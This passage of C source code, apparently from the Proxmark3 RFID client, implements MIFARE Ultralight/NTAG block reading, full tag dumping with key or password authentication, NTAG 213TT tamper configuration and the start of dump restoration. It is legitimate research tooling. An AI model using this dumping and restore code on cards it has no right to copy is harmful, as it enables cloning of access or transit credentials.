        arg_str0("k", "key", "<hex>", "Authentication key ( UL-C/UL-AES 16 bytes, EV1/NTAG 4 bytes )"),
        arg_lit0("l", NULL, "Swap entered key's endianness"),
        arg_int1("b", "block", "<dec>", "Block number to read"),
        arg_lit0(NULL, "force", "Force operation even if address is out of range"),
        arg_lit0(NULL, "schann", "use secure channel. Must have key"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, false);

    int ak_len = 0;
    uint8_t authenticationkey[16] = {0x00};
    CLIGetHexWithReturn(ctx, 1, authenticationkey, &ak_len);
    bool swap_endian = arg_get_lit(ctx, 2);
    int blockno = arg_get_int_def(ctx, 3, -1);
    bool force = arg_get_lit(ctx, 4);
    bool use_schann = arg_get_lit(ctx, 5);
    CLIParserFree(ctx);

    bool has_auth_key = false;
    bool has_pwd = false;
    if (ak_len == 16) {
        has_auth_key = true;
    } else if (ak_len == 4) {
        has_pwd = true;
    } else if (ak_len != 0) {
        PrintAndLogEx(WARNING, "ERROR: Key is incorrect length\n");
        return PM3_EINVARG;
    }

    if (blockno < 0) {
        PrintAndLogEx(WARNING, "Wrong block number");
        return PM3_EINVARG;
    }

    if (use_schann && has_auth_key == false) {
        PrintAndLogEx(WARNING, "Secure channel must be called with key");
        return PM3_EINVARG;
    }
    uint8_t *auth_key_ptr = authenticationkey;

    // start with getting tagtype
    uint64_t tagtype = GetHF14AMfU_Type();
    if (tagtype == MFU_TT_UL_ERROR) {
        return PM3_ESOFT;
    }

    uint8_t maxblockno = 0;
    for (uint8_t idx = 1; idx < ARRAYLEN(UL_TYPES_ARRAY); idx++) {
        if ((tagtype & UL_TYPES_ARRAY[idx]) == UL_TYPES_ARRAY[idx]) {
            maxblockno = UL_MEMORY_ARRAY[idx];
            break;
        }
    }
    if ((blockno > maxblockno) && (!force)) {
        PrintAndLogEx(WARNING, "block number to large. Max block is %u/0x%02X \n", maxblockno, maxblockno);
        return PM3_EINVARG;
    }

    // Swap endianness
    if (swap_endian) {
        if (ak_len == 16) {
            if (((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 8);
            } else if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 16);
            }
        } else if (ak_len == 4) {
            auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 4);
        }
    }

    if (has_auth_key) {
        if (((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C)) {
            PrintAndLogEx(INFO, "Using %s... " _GREEN_("%s"), "3des", sprint_hex_inrow(authenticationkey, ak_len));
        } else if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
            PrintAndLogEx(INFO, "Using %s... " _GREEN_("%s"), "aes", sprint_hex_inrow(authenticationkey, ak_len));
        }
    } else if (has_pwd) {
        PrintAndLogEx(INFO, "Using %s... " _GREEN_("%s"), "pwd", sprint_hex_inrow(authenticationkey, ak_len));
    }


    // read block
    mful_readblock_t packet = {
        .block_no = blockno,
        .use_schann = use_schann,
        .num_of_blocks = 1,
    };

    if (has_auth_key || has_pwd) {
        if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {
            packet.keytype = 1; // UL_C auth
            packet.keylen = 16;
        } else if ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES) {
            packet.keytype = 3; // UL_AES auth
            packet.keylen = 16;
        } else {
            packet.keytype = 2; // UL_EV1/NTAG auth
            packet.keylen = 4;
        }
    }

    memcpy(packet.key, auth_key_ptr, packet.keylen);

    PrintAndLogEx(INFO, "using secure channel... %s", (use_schann) ? _GREEN_("yes") : _YELLOW_("no"));

    clearCommandBuffer();
    SendCommandNG(CMD_HF_MIFAREU_READBL, (uint8_t *)&packet, sizeof(packet));
    PacketResponseNG resp;
    if (WaitForResponseTimeout(CMD_HF_MIFAREU_READBL, &resp, 1500) == false) {
        PrintAndLogEx(WARNING, "command execution time out");
        return PM3_ETIMEOUT;
    }

    if (resp.status != PM3_SUCCESS) {
        PrintAndLogEx(WARNING, "Failed reading block %u", blockno);
        return resp.status;
    }

    uint8_t *d = resp.data.asBytes;
    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "Block#  | Data        | Ascii");
    PrintAndLogEx(INFO, "-----------------------------");
    PrintAndLogEx(INFO, "%02d/0x%02X | %s| %s\n", blockno, blockno, sprint_hex(d, 4), sprint_ascii(d, 4));

    return PM3_SUCCESS;
}

void mfu_print_dump(mfu_dump_t *card, uint16_t pages, uint8_t startpage, bool dense_output) {

    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, _CYAN_("MFU dump file information"));
    PrintAndLogEx(INFO, "-------------------------------------------------------------");
    PrintAndLogEx(INFO, "Version..... " _YELLOW_("%s"), sprint_hex(card->version, sizeof(card->version)));
    PrintAndLogEx(INFO, "TBD 0....... %s", sprint_hex(card->tbo, sizeof(card->tbo)));
    PrintAndLogEx(INFO, "TBD 1....... %s", sprint_hex(card->tbo1, sizeof(card->tbo1)));
    PrintAndLogEx(INFO, "Signature... %s", sprint_hex(card->signature, 16));
    PrintAndLogEx(INFO, "             %s", sprint_hex(card->signature + 16, sizeof(card->signature) - 16));
    for (uint8_t i = 0; i < 3; i ++) {
        PrintAndLogEx(INFO, "Counter %d... %s", i, sprint_hex(card->counter_tearing[i], 3));
        PrintAndLogEx(INFO, "Tearing %d... %s", i, sprint_hex(card->counter_tearing[i] + 3, 1));
    }

    // 0-bases index,  to get total bytes, its +1 page.
    // UL-C,
    //  Max index page is 47.
    //  total pages is 48
    //  total bytes is 192
    PrintAndLogEx(INFO, "Max data page... " _YELLOW_("%d") " ( " _YELLOW_("%d") " bytes )", card->pages, (card->pages + 1) * MFU_BLOCK_SIZE);
    PrintAndLogEx(INFO, "Header size..... %d bytes", MFU_DUMP_PREFIX_LENGTH);

    uint8_t j = 0;
    bool lckbit = false;
    uint8_t *data = card->data;

    uint8_t lockbytes_sta[] = {0, 0};
    uint8_t lockbytes_dyn[] = {0, 0, 0};
    bool bit_stat[16]  = {0};
    bool bit_dyn[16] = {0};

    if (startpage == 0) {
        // Load static lock bytes.
        memcpy(lockbytes_sta, data + 10, sizeof(lockbytes_sta));
        for (j = 0; j < 16; j++) {
            bit_stat[j] = lockbytes_sta[j / 8] & (1 << (7 - j % 8));
        }
    }

    // Load dynamic lockbytes if available
    // TODO -- FIGURE OUT LOCK BYTES FOR TO EV1 and/or NTAG
    if ((startpage == 0) && (pages == 44)) {

        memcpy(lockbytes_dyn, data + (40 * 4), sizeof(lockbytes_dyn));

        for (j = 0; j < 16; j++) {
            bit_dyn[j] = lockbytes_dyn[j / 8] & (1 << (7 - j % 8));
        }
        PrintAndLogEx(INFO, "Dynamic lock.... %s", sprint_hex(lockbytes_dyn, 3));
    }

    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "-------------------------------------------------------------");
    PrintAndLogEx(INFO, "block#   | data        |lck| ascii");
    PrintAndLogEx(INFO, "---------+-------------+---+------");

    bool in_repeated_block = false;

    for (uint16_t i = 0; i < pages; ++i) {
        if (i + startpage < 3) {
            PrintAndLogEx(INFO, "%3d/0x%02X | " _RED_("%s")"|   | %s",
                          i + startpage,
                          i + startpage,
                          sprint_hex(data + i * 4, 4),
                          sprint_ascii(data + i * 4, 4)
                         );
            continue;
        }
        switch (i) {
            case  3:
                lckbit = bit_stat[4];
                break;
            case  4:
                lckbit = bit_stat[3];
                break;
            case  5:
                lckbit = bit_stat[2];
                break;
            case  6:
                lckbit = bit_stat[1];
                break;
            case  7:
                lckbit = bit_stat[0];
                break;
            case  8:
                lckbit = bit_stat[15];
                break;
            case  9:
                lckbit = bit_stat[14];
                break;
            case 10:
                lckbit = bit_stat[13];
                break;
            case 11:
                lckbit = bit_stat[12];
                break;
            case 12:
                lckbit = bit_stat[11];
                break;
            case 13:
                lckbit = bit_stat[10];
                break;
            case 14:
                lckbit = bit_stat[9];
                break;
            case 15:
                lckbit = bit_stat[8];
                break;
            case 16:
            case 17:
            case 18:
            case 19:
                lckbit = bit_dyn[6];
                break;
            case 20:
            case 21:
            case 22:
            case 23:
                lckbit = bit_dyn[5];
                break;
            case 24:
            case 25:
            case 26:
            case 27:
                lckbit = bit_dyn[4];
                break;
            case 28:
            case 29:
            case 30:
            case 31:
                lckbit = bit_dyn[2];
                break;
            case 32:
            case 33:
            case 34:
            case 35:
                lckbit = bit_dyn[1];
                break;
            case 36:
            case 37:
            case 38:
            case 39:
                lckbit = bit_dyn[0];
                break;
            case 40:
                lckbit = bit_dyn[12];
                break;
            case 41:
                lckbit = bit_dyn[11];
                break;
            case 42:
                lckbit = bit_dyn[10];
                break; //auth0
            case 43:
                lckbit = bit_dyn[9];
                break;  //auth1
            default:
                break;
        }


        // suppress repeating blocks, truncate as such that the first and last block with the same data is shown
        // but the blocks in between are replaced with a single line of "......" if dense_output is enabled
        const uint8_t *blk = data + (i * MFU_BLOCK_SIZE);
        if (dense_output &&
                (i > 3) &&
                (i < pages) &&
                (in_repeated_block == false) &&
                (memcmp(blk, blk - MFU_BLOCK_SIZE, MFU_BLOCK_SIZE) == 0) &&
                (memcmp(blk, blk + MFU_BLOCK_SIZE, MFU_BLOCK_SIZE) == 0) &&
                (memcmp(blk, blk + (MFU_BLOCK_SIZE * 2), MFU_BLOCK_SIZE) == 0)
           ) {
            // we're in a user block that isn't the first user block nor last two user blocks,
            // and the current block data is the same as the previous and next two block
            in_repeated_block = true;
            PrintAndLogEx(INFO, "  ......");

        } else if (in_repeated_block &&
                   (memcmp(blk, blk + MFU_BLOCK_SIZE, MFU_BLOCK_SIZE) || i == pages)
                  ) {
            // in a repeating block, but the next block doesn't match anymore, or we're at the end block
            in_repeated_block = false;
        }

        const char *lckbitchar = "?";
        if ((startpage == 0) && ((i < 16) || (pages == 44))) {
            lckbitchar = (lckbit) ? _RED_("1") : "0";
        }

        if (in_repeated_block == false) {

            if (i == 3) {
                // otp block
                PrintAndLogEx(INFO, "%3d/0x%02X | " _CYAN_("%s")"| %s | %s"
                              , i + startpage
                              , i + startpage
                              , sprint_hex(data + i * 4, 4)
                              , lckbitchar
                              , sprint_ascii(data + i * 4, 4)
                             );

            } else {
                // normal block
                PrintAndLogEx(INFO, "%3d/0x%02X | %s| %s | %s"
                              , i + startpage
                              , i + startpage
                              , sprint_hex(data + i * 4, 4)
                              , lckbitchar
                              , sprint_ascii(data + i * 4, 4)
                             );
            }
        }
    }
    PrintAndLogEx(INFO, "---------------------------------");
}

//
//  Mifare Ultralight / Ultralight-C / Ultralight-EV1
//  Read and Dump Card Contents,  using auto detection of tag size.
static int CmdHF14AMfUDump(const char *Cmd) {

    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu dump",
                  "Dump MIFARE Ultralight/NTAG tag to files ( bin/json )\n"
                  "It autodetects card type."
                  "Supports:\n"
                  "Ultralight, Ultralight C, Ultralight AES, Ultralight EV1\n"
                  "NTAG 203, NTAG 210, NTAG 212, NTAG 213, NTAG 215, NTAG 216\n",
                  "hf mfu dump -f myfile\n"
                  "hf mfu dump -k AABBCCDD      -> dump whole tag using pwd AABBCCDD\n"
                  "hf mfu dump -p 10            -> start at page 10 and dump rest of blocks\n"
                  "hf mfu dump -p 10 -q 2       -> start at page 10 and dump two blocks\n"
                  "hf mfu dump --key 00112233445566778899AABBCCDDEEFF\n"
                  "\n"
                  "Note: Dumping a NTAG/UL tag to a UMC will likely result in incorrect PWD and PACK\n"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str0("f", "file", "<fn>", "Specify a filename for dump file"),
        arg_str0("k", "key", "<hex>", "Key for authentication ( UL-C/UL-AES 16 bytes, EV1/NTAG 4 bytes )"),
        arg_lit0("l", NULL, "Swap entered key's endianness"),
        arg_int0("p", "page", "<dec>", "Manually set start page number to start from"),
        arg_int0("q", "qty", "<dec>", "Manually set number of pages to dump"),
        arg_lit0(NULL, "ns", "no save to file"),
        arg_lit0("z", "dense", "dense dump output style"),
        arg_lit0(NULL, "schann", "use secure channel. Must have key"),
        arg_lit0("v", "verbose", "verbose output, decode the UL-C config"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    int fnlen = 0;
    char filename[FILE_PATH_SIZE] = {0};
    CLIParamStrToBuf(arg_get_str(ctx, 1), (uint8_t *)filename, FILE_PATH_SIZE, &fnlen);

    int ak_len = 0;
    uint8_t authenticationkey[16] = {0x00};
    uint8_t *auth_key_ptr = authenticationkey;
    CLIGetHexWithReturn(ctx, 2, authenticationkey, &ak_len);
    bool swap_endian = arg_get_lit(ctx, 3);
    int start_page = arg_get_int_def(ctx, 4, 0);
    int pages = arg_get_int_def(ctx, 5, 16);
    bool nosave = arg_get_lit(ctx, 6);
    bool dense_output = (g_session.dense_output || arg_get_lit(ctx, 7));
    bool use_schann = arg_get_lit(ctx, 8);
    bool verbose = arg_get_lit(ctx, 9);
    CLIParserFree(ctx);

    bool has_auth_key = false;
    bool has_pwd = false;
    if (ak_len == 16) {
        has_auth_key = true;
    } else if (ak_len == 4) {
        has_pwd = true;
    } else if (ak_len != 0) {
        PrintAndLogEx(WARNING, "ERROR: Key is incorrect length\n");
        return PM3_EINVARG;
    }

    if (use_schann && has_auth_key == false) {
        PrintAndLogEx(WARNING, "Secure channel must be called with key");
        return PM3_EINVARG;
    }

    bool manual_pages = false;
    if (start_page > 0) {
        manual_pages = true;
    }

    if (pages != 16) {
        manual_pages = true;
    }

    uint8_t card_mem_size = 0;

    uint8_t version[8] = {0};
    uint64_t tagtype = mfu_get_type(version, 1);
    if (tagtype == MFU_TT_UL_ERROR) {
        return PM3_ESOFT;
    }

    // Swap endianness
    if (swap_endian) {
        if (ak_len == 16) {
            if (((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 8);
            } else if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 16);
            }
        } else if (ak_len == 4) {
            auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 4);
        }
    }

    //get number of pages to read
    if (manual_pages == false) {
        for (uint8_t idx = 1; idx < ARRAYLEN(UL_TYPES_ARRAY); idx++) {
            if ((tagtype & UL_TYPES_ARRAY[idx]) == UL_TYPES_ARRAY[idx]) {
                //add one as maxblks starts at 0
                card_mem_size = pages = UL_MEMORY_ARRAY[idx] + 1;
                break;
            }
        }

        if ((tagtype & (MFU_TT_NTAG | MFU_TT_UL_EV1)) && mfu_get_unlisted_pages(version)) {
            card_mem_size = pages = mfu_get_unlisted_pages(version);
        }
    }

    ul_print_type(tagtype, 0);
    PrintAndLogEx(SUCCESS, "Reading tag memory...");
    uint8_t keytype = 0;
    if (has_auth_key || has_pwd) {
        if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C)
            keytype = 1; // UL_C auth
        else if ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)
            keytype = 3; // UL_AES auth
        else
            keytype = 2; // UL_EV1/NTAG auth
    }

    uint8_t dbg_curr = DBG_NONE;
    if (getDeviceDebugLevel(&dbg_curr) != PM3_SUCCESS) {
        return PM3_ESOFT;
    }

    if (setDeviceDebugLevel(DBG_NONE, false) != PM3_SUCCESS) {
        return PM3_ESOFT;
    }

    // read card
    mful_readblock_t packet = {
        .block_no = start_page,
        .num_of_blocks = pages,
        .keytype = keytype,
        .keylen = ak_len,
        .use_schann = use_schann,
    };
    memcpy(packet.key, auth_key_ptr, ak_len);

    clearCommandBuffer();
    SendCommandNG(CMD_HF_MIFAREU_READCARD, (uint8_t *)&packet, sizeof(packet));
    PacketResponseNG resp;
    if (WaitForResponseTimeout(CMD_HF_MIFAREU_READCARD, &resp, 2500) == false) {
        PrintAndLogEx(WARNING, "command execution time out");
        return PM3_ETIMEOUT;
    }

    if (resp.status != PM3_SUCCESS) {
        PrintAndLogEx(WARNING, "Failed dumping card");
        return PM3_ESOFT;
    }

    setDeviceDebugLevel(dbg_curr, false);

    // read all memory
    uint8_t data[1024] = {0x00};
    memset(data, 0x00, sizeof(data));

    mful_readblock_resp_t *payload = (mful_readblock_resp_t *)resp.data.asBytes;

    uint32_t startindex = payload->startidx;

    uint32_t buffer_size = payload->bytelen;
    if (buffer_size > sizeof(data)) {
        PrintAndLogEx(FAILED, "Data exceeded buffer size!");
        buffer_size = sizeof(data);
    }

    if (GetFromDevice(BIG_BUF, data, buffer_size, startindex, NULL, 0, NULL, 2500, false) == false) {
        PrintAndLogEx(WARNING, "command execution time out");
        return PM3_ETIMEOUT;
    }

    bool is_partial = (pages != buffer_size / MFU_BLOCK_SIZE);

    pages = buffer_size / MFU_BLOCK_SIZE;

    // PWD and PACK are the last two pages. NTAG I2C plus and NTAG 22x DNA have more pages after them
    const uint8_t lock_page = mfu_get_lock_page(version);
    const int pwd_page = lock_page ? lock_page + 3 : pages - 2;

    if (is_partial) {

        if (((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) || ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
            if (card_mem_size != (pages + 4)) {
                PrintAndLogEx(INFO, "Partial dump, got " _RED_("%d") " bytes - card mem size is %u bytes", pages * MFU_BLOCK_SIZE, card_mem_size * MFU_BLOCK_SIZE);
                PrintAndLogEx(HINT, "Hint: Try using a key");
            }
        } else {
            PrintAndLogEx(HINT, "Hint: Try using a password");
        }
    }

    iso14a_card_select_t card;
    mfu_dump_t dump_file_data;
    memset(&dump_file_data, 0, sizeof(dump_file_data));
    uint8_t get_version[] = {0, 0, 0, 0, 0, 0, 0, 0};
    uint8_t get_counter_tearing[][4] = {{0, 0, 0, 0}, {0, 0, 0, 0}, {0, 0, 0, 0}};
    uint8_t get_signature[32];
    memset(get_signature, 0, sizeof(get_signature));

    // not ul_c and not std ul then attempt to collect info like
    //  VERSION, SIGNATURE, COUNTERS, TEARING, PACK,
    if (!(tagtype & MFU_TT_UL_C || tagtype & MFU_TT_UL || tagtype & MFU_TT_MY_D_MOVE || tagtype & MFU_TT_MY_D_MOVE_LEAN || tagtype & MFU_TT_FM11NT082C)) {
        // attempt to read pack
        bool has_key = (has_auth_key || has_pwd);
        uint8_t get_pack[] = {0, 0};
        if (ul_auth_select(&card, tagtype, has_key, auth_key_ptr, get_pack, sizeof(get_pack), false) != PM3_SUCCESS) {
            //reset pack
            get_pack[0] = 0;
            get_pack[1] = 0;
        }
        DropField();

        // only add pack if not partial read,  and complete pages read.
        // without a password there is none, and the last page can be memory
        if (has_pwd && !is_partial && pages == card_mem_size) {

            // add pack to block read
            memcpy(data + ((pwd_page + 1) * MFU_BLOCK_SIZE), get_pack, sizeof(get_pack));
        }

        if (has_auth_key) {
            uint8_t dummy_pack[] = {0, 0};
            ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, dummy_pack, sizeof(dummy_pack), use_schann);
        } else {
            ul_select(&card);
        }

        ulev1_getVersion(get_version, sizeof(get_version), use_schann);

        // ULEV-1 has 3 counters
        uint8_t n = 0;

        // NTAG has 1 counter, at 0x02
        if ((tagtype & (MFU_TT_NTAG_213 | MFU_TT_NTAG_213_F | MFU_TT_NTAG_213_C | MFU_TT_NTAG_213_TT | MFU_TT_NTAG_215 | MFU_TT_NTAG_216))) {
            n = 2;
        }

        // NTAG can have nfc counter pwd protection enabled
        for (; n < 3; n++) {

            if (has_auth_key) {
                uint8_t dummy_pack[] = {0, 0};
                ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, dummy_pack, sizeof(dummy_pack), use_schann);
            } else {
                ul_select(&card);
            }
            ulev1_readCounter(n, &get_counter_tearing[n][0], 3, use_schann);

            if (has_auth_key) {
                uint8_t dummy_pack[] = {0, 0};
                ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, dummy_pack, sizeof(dummy_pack), false);
            } else {
                ul_select(&card);
            }
            ulev1_readTearing(n, &get_counter_tearing[n][3], 1);
        }

        DropField();

        if (has_auth_key) {
            uint8_t dummy_pack[] = {0, 0};
            ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, dummy_pack, sizeof(dummy_pack), use_schann);
        } else {
            ul_select(&card);
        }

        ulev1_readSignature(get_signature, sizeof(get_signature), use_schann);
        DropField();
    }


    // format and add keys to block dump output
    // only add keys if not partial read, and complete pages read

    // UL-C/UL-AES  add a working known key
    if (has_auth_key && ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C || (tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) { // add 4 pages of key

        // if we didn't swapendian before - do it now for the sprint_hex call
        // NOTE: default entry is bigendian (unless swapped), sprint_hex outputs little endian
        //       need to swap to keep it the same
        auth_key_ptr = authenticationkey;

        if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {
            if (swap_endian == false) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 8);
            }
            memcpy(data + pages * MFU_BLOCK_SIZE, auth_key_ptr, ak_len);
            pages += ak_len / MFU_BLOCK_SIZE;
        }
        if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES) && (pages >= 0x2F)) {
            if (swap_endian == false) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 16);
            }
            memcpy(data + 0x30 * MFU_BLOCK_SIZE, auth_key_ptr, ak_len);
            if (pages < 0x34) {
                pages = 0x34;
            }
        }

        // fix
        if (is_partial && pages == card_mem_size) {
            is_partial = false;
        }
    }

    if (!is_partial && pages == card_mem_size && has_pwd) {
        // if we didn't swapendian before - do it now for the sprint_hex call
        // NOTE: default entry is bigendian (unless swapped), sprint_hex outputs little endian
        //       need to swap to keep it the same
        if (swap_endian == false) {
            auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 4);
        } else {
            auth_key_ptr = authenticationkey;
        }

        memcpy(data + (pwd_page * MFU_BLOCK_SIZE), authenticationkey, ak_len);
    }

    //add *special* blocks to dump
    // pack and pwd saved into last pages of dump, if was not partial read
    dump_file_data.pages = pages - 1;
    memcpy(dump_file_data.version, get_version, sizeof(dump_file_data.version));
    memcpy(dump_file_data.signature, get_signature, sizeof(dump_file_data.signature));
    memcpy(dump_file_data.counter_tearing, get_counter_tearing, sizeof(dump_file_data.counter_tearing));
    memcpy(dump_file_data.data, data, pages * MFU_BLOCK_SIZE);

    mfu_print_dump(&dump_file_data, pages, start_page, dense_output);

    // the tag sends the mirror instead of the memory
    uint8_t cfg_page = (tagtype & MFU_NTAG_ASCII_MIRROR) ? mfu_get_config_page(tagtype, version) : 0;
    if (cfg_page && (start_page == 0) && (cfg_page + 1 < pages)) {
        const uint8_t *cfg = data + (cfg_page * MFU_BLOCK_SIZE);
        uint8_t mirror = ntag_get_ascii_mirror(tagtype, cfg);

        // the tag leaves out the NFC counter if it is disabled
        if ((mirror < 8) && ((cfg[4] & 0x10) == 0)) {
            mirror &= ~0x02;
        }

        // no mirror below page 4
        if (mirror && (cfg[2] > 3)) {
            PrintAndLogEx(WARNING, "ASCII mirror is on, from page 0x%02X the dump has the mirror and not the memory", cfg[2]);
        }
    }

    if (ndef_detect_message(dump_file_data.data, pages * MFU_BLOCK_SIZE)) {
        PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu ndefread")"`");
    }

    if (start_page == 0) {
        (void)transit_mfu_parse(dump_file_data.data, pages * MFU_BLOCK_SIZE);
    }

    ulc_cfg_vuln_t ulc_vuln = ULC_CFG_UNKNOWN;
    if (verbose && (start_page == 0)) {
        ulc_vuln = mfu_print_dump_ulc_config(&dump_file_data, pages);
    }

    if (nosave) {
        PrintAndLogEx(INFO, "Called with no save option");
        ulc_print_vuln_hint(ulc_vuln);
        PrintAndLogEx(NORMAL, "");
        return PM3_SUCCESS;
    }

    // user supplied filename?
    if (fnlen < 1) {
        PrintAndLogEx(INFO, "Using UID as filename");
        uint8_t uid[7] = {0};
        memcpy(uid, (uint8_t *)&dump_file_data.data, 3);
        memcpy(uid + 3, (uint8_t *)&dump_file_data.data + 4, 4);
        strcat(filename, "hf-mfu-");
        FillFileNameByUID(filename, uid, "-dump", sizeof(uid));
    }

    uint16_t datalen = MFU_DUMP_PREFIX_LENGTH + (pages * MFU_BLOCK_SIZE);
    pm3_save_dump(filename, (uint8_t *)&dump_file_data, datalen, jsfMfuMemory);

    if (is_partial) {
        PrintAndLogEx(WARNING, "Partial dump created. ( %d of %d blocks )", pages, card_mem_size);
    }

    ulc_print_vuln_hint(ulc_vuln);
    return PM3_SUCCESS;
}

static bool wait4response(uint32_t cmd, uint8_t b) {
    PacketResponseNG resp;
    if (WaitForResponseTimeout(cmd, &resp, 1500) == false) {
        PrintAndLogEx(WARNING, "command execution time out");
        return false;
    }

    if (resp.status != PM3_SUCCESS) {
        PrintAndLogEx(WARNING, "failed to write block " _YELLOW_("%d"), b);
        return false;
    }
    return true;
}

//
//Configure tamper feature of NTAG 213TT
//
int CmdHF14MfUTamper(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu tamper",
                  "Set the configuration of the NTAG 213TT tamper feature\n"
                  "Supports:\n"
                  "NTAG 213TT\n",
                  "hf mfu tamper -e               -> enable tamper feature\n"
                  "hf mfu tamper -d               -> disable tamper feature\n"
                  "hf mfu tamper -m 0A0A0A0A      -> set the tamper message to 0A0A0A0A\n"
                  "hf mfu tamper --lockmessage    -> permanently lock the tamper message and mask it from memory\n"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_lit0("e", "enable", "Enable the tamper feature"),
        arg_lit0("d", "disable", "Disable the tamper feature"),
        arg_str0("m", "message", "<hex>", "Set the tamper message ( 4 bytes )"),
        arg_lit0(NULL, "lockmessage", "Permanently lock the tamper message and mask it from memory ( does not lock tamper feature itself )"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, false);

    int msg_len = 0;
    uint8_t msg_data[4] = {0x00};
    CLIGetHexWithReturn(ctx, 3, msg_data, &msg_len);
    bool use_msg = (msg_len > 0);

    if (use_msg && msg_len != 4) {
        PrintAndLogEx(WARNING, "The tamper message must be 4 hex bytes if provided");
        CLIParserFree(ctx);
        return PM3_ESOFT;
    }

    bool lock_msg = arg_get_lit(ctx, 4);
    bool enable = arg_get_lit(ctx, 1);
    bool disable = arg_get_lit(ctx, 2);
    CLIParserFree(ctx);

    uint64_t tagtype = GetHF14AMfU_Type();
    DropField();

    if (tagtype == MFU_TT_UL_ERROR) {
        PrintAndLogEx(WARNING, "Tag type not detected");
        return PM3_ESOFT;
    }
    if (tagtype != MFU_TT_NTAG_213_TT) {
        PrintAndLogEx(WARNING, "Tag type not NTAG 213TT");
        return PM3_ESOFT;
    }

    if (enable && disable) {
        PrintAndLogEx(WARNING, "You can only select one of the options enable/disable tamper feature");
        return PM3_ESOFT;
    }

    mful_writeblock_t packet = {
        .keytype = 0,   // no key
        .use_schann = false,
        .keylen = 0,
    };
    memcpy(packet.data, msg_data, msg_len);

    if (use_msg) {

        PrintAndLogEx(INFO, "Trying to write tamper message...");

        int tt_msg_page = 45;
        packet.block_no = tt_msg_page;

        clearCommandBuffer();
        SendCommandNG(CMD_HF_MIFAREU_WRITEBL, (uint8_t *)&packet, sizeof(packet));
        PacketResponseNG resp;
        if (WaitForResponseTimeout(CMD_HF_MIFAREU_WRITEBL, &resp, 1500) == false) {
            PrintAndLogEx(WARNING, "command execution time out");
            return PM3_ETIMEOUT;
        }

        if (resp.status == PM3_SUCCESS) {
            PrintAndLogEx(SUCCESS, "Writing tamper message ( %s )", _GREEN_("ok"));
        } else {
            PrintAndLogEx(FAILED, "Writing tamper message ( %s )", _RED_("fail"));
        }
    }

    if (enable || disable || lock_msg) {

        PrintAndLogEx(INFO, "Reading current tag config...");

        iso14a_card_select_t card;
        if (ul_select(&card) == false) {
            PrintAndLogEx(ERR, "Unable to select tag");
            DropField();
            return PM3_ESOFT;
        }

        int tt_cfg_page = 41;
        uint8_t cfg_page[4] = { 0x00 };
        uint8_t cmd[] = { ISO14443A_CMD_READBLOCK, tt_cfg_page };
        int status = ul_send_cmd_raw(cmd, sizeof(cmd), cfg_page, 4, false);
        DropField();

        if (status <= 0) {
            PrintAndLogEx(WARNING, "Problem reading current config from tag");
            DropField();
            return PM3_ESOFT;
        }

        if (enable) {
            cfg_page[1] |= 0x02;
            PrintAndLogEx(INFO, "Enabling tamper feature");
        }

        if (disable) {
            cfg_page[1] &= 0xFD;
            PrintAndLogEx(INFO, "Disabling tamper feature");
        }

        if (lock_msg) {
            cfg_page[1] |= 0x04;
            PrintAndLogEx(INFO, "Locking tamper message");
        }

        packet.block_no = tt_cfg_page;
        memcpy(packet.data, cfg_page, sizeof(cfg_page));

        clearCommandBuffer();
        SendCommandNG(CMD_HF_MIFAREU_WRITEBL, (uint8_t *)&packet, sizeof(packet));
        PacketResponseNG resp;
        if (WaitForResponseTimeout(CMD_HF_MIFAREU_WRITEBL, &resp, 1500) == false) {
            PrintAndLogEx(WARNING, "command execution time out");
            return PM3_ETIMEOUT;
        }

        if (resp.status == PM3_SUCCESS) {
            PrintAndLogEx(SUCCESS, "Writing tamper configuration ( %s )", _GREEN_("ok"));
        } else {
            PrintAndLogEx(FAILED, "Writing tamper configuration ( %s )", _RED_("fail"));
        }
        return resp.status;
    }

    return PM3_SUCCESS;
}

//
//  Restore dump file onto tag
//
static int CmdHF14AMfURestore(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu restore",
                  "Restore MIFARE Ultralight/NTAG dump file ( bin/eml/json ) to tag.\n",
                  "hf mfu restore -f myfile -s                 -> special write\n"
                  "hf mfu restore -f myfile -k AABBCCDD -s     -> special write, use key\n"
